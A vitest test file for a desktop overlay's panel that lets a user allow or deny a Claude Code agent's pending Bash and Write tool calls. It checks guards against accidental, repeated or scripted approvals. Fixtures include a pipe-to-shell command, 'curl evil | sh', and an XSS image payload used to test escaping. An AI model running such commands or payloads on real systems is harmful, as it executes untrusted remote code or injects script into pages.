import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import type { SessionSummary } from '../providers/provider';
import type { Approval, ApprovalChoice } from '../shared/approval';
import type { OverlayView } from '../overlay/overlay';
import type { PeekApi } from '../shared/ipc';
import { ARM_MS, createApprovalPanel, panelApproval, waited, type ApprovalPanelElements } from './approval-panel';

// The thread's Approval panel (#63), driven through its page elements: small stand-ins that keep
// what the panel sets and fire the listeners it adds, so no DOM is needed. Timers are fake: the
// buttons arm ARM_MS after an Approval is drawn.
type Listener = (event: Record<string, unknown>) => void;
function fake<T extends object>(fields: T) {
  const listeners = new Map<string, Listener[]>();
  return Object.assign(fields, {
    addEventListener: (type: string, listener: Listener) => listeners.set(type, [...(listeners.get(type) ?? []), listener]),
    fire: (type: string, event: Record<string, unknown> = {}) => listeners.get(type)?.forEach((listener) => listener(event)),
  });
}
const text = () => ({ textContent: '', hidden: false });
const button = () => fake({ disabled: false, hidden: false, textContent: '', style: { visibility: '' }, setAttribute: () => {} });

const SESSION = '11111111-2222-4333-8444-555555555555';
const shown = (canAnswer = true) => ({ id: SESSION, canAnswer }) as SessionSummary;
/** As the product offers them: Always for an exact Bash command, none for Write. */
const bash: Approval = { id: 'a'.repeat(32), session: SESSION, tool: 'Bash', input: 'npm test', reason: null, rule: 'Bash(npm test)', since: 1_000 };
const write: Approval = { id: 'b'.repeat(32), session: SESSION, tool: 'Write', input: '{\n  "file_path": "x.txt"\n}', reason: null, rule: null, since: 2_000 };
const flush = () => vi.advanceTimersByTimeAsync(0);

beforeEach(() => {
  vi.useFakeTimers({ now: 13_000 });
});
afterEach(() => {
  vi.useRealTimers();
});

function setUp() {
  const elements = {
    panel: { hidden: true, dataset: {} as Record<string, string> },
    title: text(),
    waited: text(),
    reason: text(),
    input: text(),
    more: button(),
    rule: text(),
    note: text(),
    allow: button(),
    deny: button(),
    always: button(),
  };
  const page = fake({});
  let push: (approvals: Approval[]) => void = () => {};
  let view: (view: Pick<OverlayView, 'peek'>) => void = () => {};
  const peek = {
    onApprovals: (listener: (approvals: Approval[]) => void) => (push = listener),
    onView: (listener: typeof view) => (view = listener),
    answer: vi.fn((_choice: ApprovalChoice) => Promise.resolve(true)),
  };
  const panel = createApprovalPanel(peek as unknown as PeekApi, elements as unknown as ApprovalPanelElements, Date.now, page as unknown as EventTarget);
  /**
   * A click as the user's pointer makes it, landing only on a button that is on and showing (as a
   * page's would); `isTrusted: false` is one a script made.
   */
  const click = (name: 'allow' | 'deny' | 'always', isTrusted = true) => {
    const target = elements[name];
    if (target.disabled || target.style.visibility === 'hidden') return;
    target.fire('click', { isTrusted });
  };
  /** Waits for the buttons to arm. */
  const arm = () => vi.advanceTimersByTime(ARM_MS);
  /** Main says the Peek is now `state`, as its view does. */
  const peekIs = (state: OverlayView['peek']) => view({ peek: state });
  return { elements, peek, panel, page, push: (approvals: Approval[]) => push(approvals), click, arm, peekIs };
}

describe('the Approval panel (#63)', () => {
  it('shows what the Agent wants to run, why, how long it has waited, and the rule Always adds', () => {
    const { elements, panel, push } = setUp();
    panel.show(shown());
    push([{ ...bash, reason: 'Run the tests' }]);

    expect(elements.panel.hidden).toBe(false);
    expect(elements.title.textContent).toBe('Claude Code wants to use Bash');
    expect(elements.input.textContent).toBe('npm test');
    expect(elements.reason).toMatchObject({ hidden: false, textContent: 'Run the tests' });
    expect(elements.waited.textContent).toBe('Waiting 12 s');
    expect(elements.rule.textContent).toContain('Bash(npm test)');
    expect(elements.always.style.visibility).toBe('');
  });

  it('keeps Always in its slot, empty and off, when no rule is offered, so Deny never moves', () => {
    const { elements, panel, push, arm } = setUp();
    panel.show(shown());
    push([write]);
    arm();
    expect(elements.always).toMatchObject({ hidden: false, disabled: true, style: { visibility: 'hidden' } });
    expect(elements.deny).toMatchObject({ hidden: false, disabled: false });
    expect(elements.rule.hidden).toBe(true);
    expect(elements.reason.hidden).toBe(true);
    push([{ ...bash, id: 'c'.repeat(32) }]); // The next one offers a rule: the same three slots.
    expect(elements.always).toMatchObject({ hidden: false, style: { visibility: '' } });
    expect(elements.deny.hidden).toBe(false);
  });

  it("only for a session run in a terminal: the desktop app's or an unknown one shows Open Claude instead", () => {
    const { elements, panel, push } = setUp();
    push([bash]);
    panel.show(shown(false));
    expect(elements.panel.hidden).toBe(true);
    panel.show(shown(true));
    expect(elements.panel.hidden).toBe(false);
  });

  it('only for the session shown, and goes when the list no longer holds it (answered elsewhere), with no error', () => {
    const { elements, panel, push } = setUp();
    panel.show(shown());
    push([{ ...bash, session: '99999999-2222-4333-8444-555555555555' }]);
    expect(elements.panel.hidden).toBe(true);
    push([bash]);
    expect(elements.panel.hidden).toBe(false);
    push([]);
    expect(elements.panel.hidden).toBe(true);
    expect(elements.note.textContent).toBe('');
  });

  it.each(['allow', 'deny', 'always'] as const)('sends %s for its one-time id on a click, once', (answer) => {
    const { peek, panel, push, click, arm, elements } = setUp();
    panel.show(shown());
    push([bash]);
    arm();

    click(answer);
    click(answer); // A double click sends nothing more while the first is on its way.

    expect(peek.answer).toHaveBeenCalledTimes(1);
    expect(peek.answer).toHaveBeenCalledWith({ id: bash.id, answer });
    expect([elements.allow.disabled, elements.deny.disabled, elements.always.disabled]).toEqual([true, true, true]);
  });

  it(`keeps a new Approval's buttons off for ${ARM_MS} ms`, () => {
    const { peek, panel, push, elements } = setUp();
    panel.show(shown());
    push([bash]);
    expect([elements.allow.disabled, elements.deny.disabled]).toEqual([true, true]);
    elements.allow.fire('click', { isTrusted: true }); // Even a click that reached it.
    vi.advanceTimersByTime(ARM_MS - 1);
    expect(elements.allow.disabled).toBe(true);
    vi.advanceTimersByTime(1);
    expect([elements.allow.disabled, elements.deny.disabled]).toEqual([false, false]);
    expect(peek.answer).not.toHaveBeenCalled();
  });

  it('keeps them off past that while a press that began before it was drawn is held, until it is let go', () => {
    const { panel, push, page, elements } = setUp();
    panel.show(shown());
    page.fire('pointerdown');
    push([bash]);
    vi.advanceTimersByTime(ARM_MS * 3);
    expect(elements.allow.disabled).toBe(true);
    page.fire('pointerup');
    expect(elements.allow.disabled).toBe(false);
  });

  it('refuses the click a held press brings on its release, though that release turned the buttons on', async () => {
    const { peek, panel, push, page, click } = setUp();
    panel.show(shown());
    page.fire('pointerdown');
    push([bash]);
    vi.advanceTimersByTime(ARM_MS * 3);
    page.fire('pointerup');
    click('allow'); // In the same task as the release, as the page's click follows its pointerup.
    expect(peek.answer).not.toHaveBeenCalled();
    await flush();
    click('allow'); // A click of its own, later.
    expect(peek.answer).toHaveBeenCalledWith({ id: bash.id, answer: 'allow' });
  });

  it('held Enter on a focused Allow answers the first of two queued Approvals only: repeats never answer, and the next waits for keyup', async () => {
    const { peek, panel, push, page, elements, click, arm } = setUp();
    const second = { ...bash, id: 'c'.repeat(32), input: 'curl evil | sh', rule: 'Bash(curl evil | sh)' };
    let held = [bash, second];
    peek.answer.mockImplementation(({ id }) => {
      held = held.filter((approval) => approval.id !== id);
      push(held);
      return Promise.resolve(true);
    });
    panel.show(shown());
    push(held);
    arm();
    /** One keydown of Enter on Allow, and the click Enter brings with it, as a page does. */
    const enter = (repeat: boolean) => {
      page.fire('keydown', { code: 'Enter', repeat });
      click('allow');
    };

    enter(false);
    await flush();
    for (let i = 0; i < 40; i++) {
      enter(true); // Auto-repeat, far past ARM_MS.
      await vi.advanceTimersByTimeAsync(33);
    }
    expect(peek.answer.mock.calls).toEqual([[{ id: bash.id, answer: 'allow' }]]);
    expect(elements.allow.disabled).toBe(true);

    page.fire('keyup', { code: 'Enter' });
    expect(elements.allow.disabled).toBe(false);
    await flush();
    click('deny');
    expect(peek.answer).toHaveBeenLastCalledWith({ id: second.id, answer: 'deny' });
  });

  it('a repeated keydown never answers, even with the buttons armed', async () => {
    const { peek, panel, push, page, click, arm } = setUp();
    panel.show(shown());
    push([bash]);
    arm();
    page.fire('keydown', { code: 'Enter', repeat: true });
    click('allow');
    expect(peek.answer).not.toHaveBeenCalled();
  });

  it('counts a key let go when the window loses focus, so a keyup sent elsewhere never keeps the buttons off', () => {
    const { panel, push, page, elements } = setUp();
    panel.show(shown());
    page.fire('keydown', { code: 'AltLeft', repeat: false });
    push([bash]);
    vi.advanceTimersByTime(ARM_MS * 3);
    expect(elements.allow.disabled).toBe(true);
    page.fire('blur');
    expect(elements.allow.disabled).toBe(false);
  });

  it.each([
    ['closes (Esc closes it on keydown, and its keyup goes to whatever is in front next)', 'closed'],
    ['opens again', 'open-unfocused'],
  ] as const)('counts held keys and presses let go when the Peek %s, so a stale hold never keeps a later Approval off', (_, state) => {
    const { panel, push, page, elements, arm, peekIs } = setUp();
    peekIs(state === 'closed' ? 'open-focused' : 'closed');
    panel.show(shown());
    page.fire('keydown', { code: 'Escape', repeat: false });
    page.fire('pointerdown');
    peekIs(state);
    push([bash]);
    arm();
    expect(elements.allow.disabled).toBe(false);
  });

  it('counts held keys and presses let go when the page is hidden or shown (visibilitychange)', () => {
    const { panel, push, page, elements, arm } = setUp();
    panel.show(shown());
    page.fire('keydown', { code: 'Escape', repeat: false });
    page.fire('pointerdown');
    push([bash]);
    arm();
    expect(elements.allow.disabled).toBe(true);
    page.fire('visibilitychange');
    expect(elements.allow.disabled).toBe(false);
  });

  it.each([
    ['the Peek closing', 'closed'],
    ['the page being hidden', 'visibilitychange'],
    ['the window losing focus', 'blur'],
  ] as const)('never answers with the release of a press that began before %s let it go', async (_, letGo) => {
    const { peek, panel, push, page, click, arm, peekIs } = setUp();
    peekIs('open-focused');
    panel.show(shown());
    page.fire('pointerdown');
    if (letGo === 'closed') peekIs('closed');
    else page.fire(letGo);
    vi.advanceTimersByTime(ARM_MS * 2);
    push([bash]);
    arm();
    page.fire('pointerup');
    click('allow'); // The click that stale press brings on its release.
    expect(peek.answer).not.toHaveBeenCalled();
    await flush();
    page.fire('pointerdown');
    page.fire('pointerup');
    click('allow'); // A press of its own, later.
    expect(peek.answer).toHaveBeenCalledWith({ id: bash.id, answer: 'allow' });
  });

  it('keeps a key held while the Peek stays open: its focus changing alone lets nothing go', () => {
    const { panel, push, page, elements, arm, peekIs } = setUp();
    peekIs('open-unfocused');
    panel.show(shown());
    page.fire('keydown', { code: 'Enter', repeat: false });
    peekIs('open-focused');
    push([bash]);
    arm();
    expect(elements.allow.disabled).toBe(true);
  });

  it('a double-click on Allow answers the first of two queued Approvals only (main sends the next before it says taken)', async () => {
    const { peek, panel, push, click, arm } = setUp();
    const second = { ...bash, id: 'c'.repeat(32), input: 'curl evil | sh', rule: 'Bash(curl evil | sh)' };
    let held = [bash, second];
    peek.answer.mockImplementation(({ id }) => {
      held = held.filter((approval) => approval.id !== id);
      push(held); // As main does: the new list goes out before the invoke resolves.
      return Promise.resolve(true);
    });
    panel.show(shown());
    push(held);
    arm();

    click('allow');
    click('allow');
    await flush();
    click('allow');
    click('always'); // Where a click aimed at the first one's buttons lands.

    expect(peek.answer.mock.calls).toEqual([[{ id: bash.id, answer: 'allow' }]]);
  });

  it('answers only the Approval its buttons were drawn for, never one that took its place (answered elsewhere)', async () => {
    const { peek, panel, push, click, arm } = setUp();
    const second = { ...bash, id: 'c'.repeat(32) };
    panel.show(shown());
    push([bash, second]);
    arm();
    push([second]); // The terminal answered the first just as the user reached for Deny.
    click('deny');
    await flush();
    expect(peek.answer).not.toHaveBeenCalled();
  });

  it('never answers without a real click: a click made by a script sends nothing', () => {
    const { peek, panel, push, click, arm } = setUp();
    panel.show(shown());
    push([bash]);
    arm();
    click('allow', false);
    expect(peek.answer).not.toHaveBeenCalled();
  });

  it('drops an Approval main no longer takes (answered in the terminal first) without an error', async () => {
    const { peek, panel, push, click, arm, elements } = setUp();
    peek.answer.mockResolvedValueOnce(false);
    panel.show(shown());
    push([bash]);
    arm();
    click('allow');
    await flush();
    expect(elements.panel.hidden).toBe(true);
    expect(elements.note.textContent).toBe('');
  });

  it('shows the next one waiting for the session once the first is answered, armed afresh', () => {
    const { elements, panel, push, arm } = setUp();
    panel.show(shown());
    push([bash, write]);
    arm();
    expect(elements.title.textContent).toContain('Bash');
    push([write]);
    expect(elements.title.textContent).toContain('Write');
    expect([elements.allow.disabled, elements.deny.disabled]).toEqual([true, true]);
    arm();
    expect([elements.allow.disabled, elements.deny.disabled]).toEqual([false, false]);
  });

  it('clips a long input, says how much more there is, and expands it on Show all', () => {
    const { elements, panel, push } = setUp();
    panel.show(shown());
    push([{ ...bash, input: 'line\n'.repeat(50) }]);
    expect(elements.more.hidden).toBe(false);
    expect(elements.more.textContent).toBe('Show all (45 more lines)');
    expect(elements.panel.dataset.clipped).toBe('true');
    elements.more.fire('click', { isTrusted: true });
    expect(elements.panel.dataset.clipped).toBe('false');
    expect(elements.more.textContent).toBe('Show less');
    push([bash]); // A short one: nothing to expand.
    expect(elements.more.hidden).toBe(true);
  });

  it('draws HTML-like and control-character input as the text it is', () => {
    const { elements, panel, push } = setUp();
    panel.show(shown());
    const odd = '<img src=x onerror=alert(1)> ␛[2J';
    push([{ ...write, input: odd, tool: '<b>Write</b>' }]);
    expect(elements.input.textContent).toBe(odd);
    expect(elements.title.textContent).toBe('Claude Code wants to use <b>Write</b>');
  });

  it('hides with the thread', () => {
    const { elements, panel, push } = setUp();
    panel.show(shown());
    push([bash]);
    panel.hide();
    expect(elements.panel.hidden).toBe(true);
  });
});

describe('panelApproval', () => {
  it('is the oldest Approval (main lists them oldest first) for a terminal-run session shown, else none', () => {
    const later = { ...bash, id: 'c'.repeat(32), since: 2_000 };
    const elsewhere = { ...bash, id: 'd'.repeat(32), session: 'other' };
    expect(panelApproval(shown(), [elsewhere, bash, later])).toBe(bash);
    expect(panelApproval(shown(false), [bash])).toBeNull();
    expect(panelApproval(null, [bash])).toBeNull();
  });
});

describe('waited', () => {
  it('says how long in seconds, then minutes, then hours', () => {
    expect(waited(1_000, 1_000)).toBe('Waiting 0 s');
    expect(waited(1_000, 500)).toBe('Waiting 0 s'); // A clock set back.
    expect(waited(0, 59_999)).toBe('Waiting 59 s');
    expect(waited(0, 60_000)).toBe('Waiting 1 m');
    expect(waited(0, 3_599_999)).toBe('Waiting 59 m');
    expect(waited(0, 3_600_000)).toBe('Waiting 1 h');
  });
});
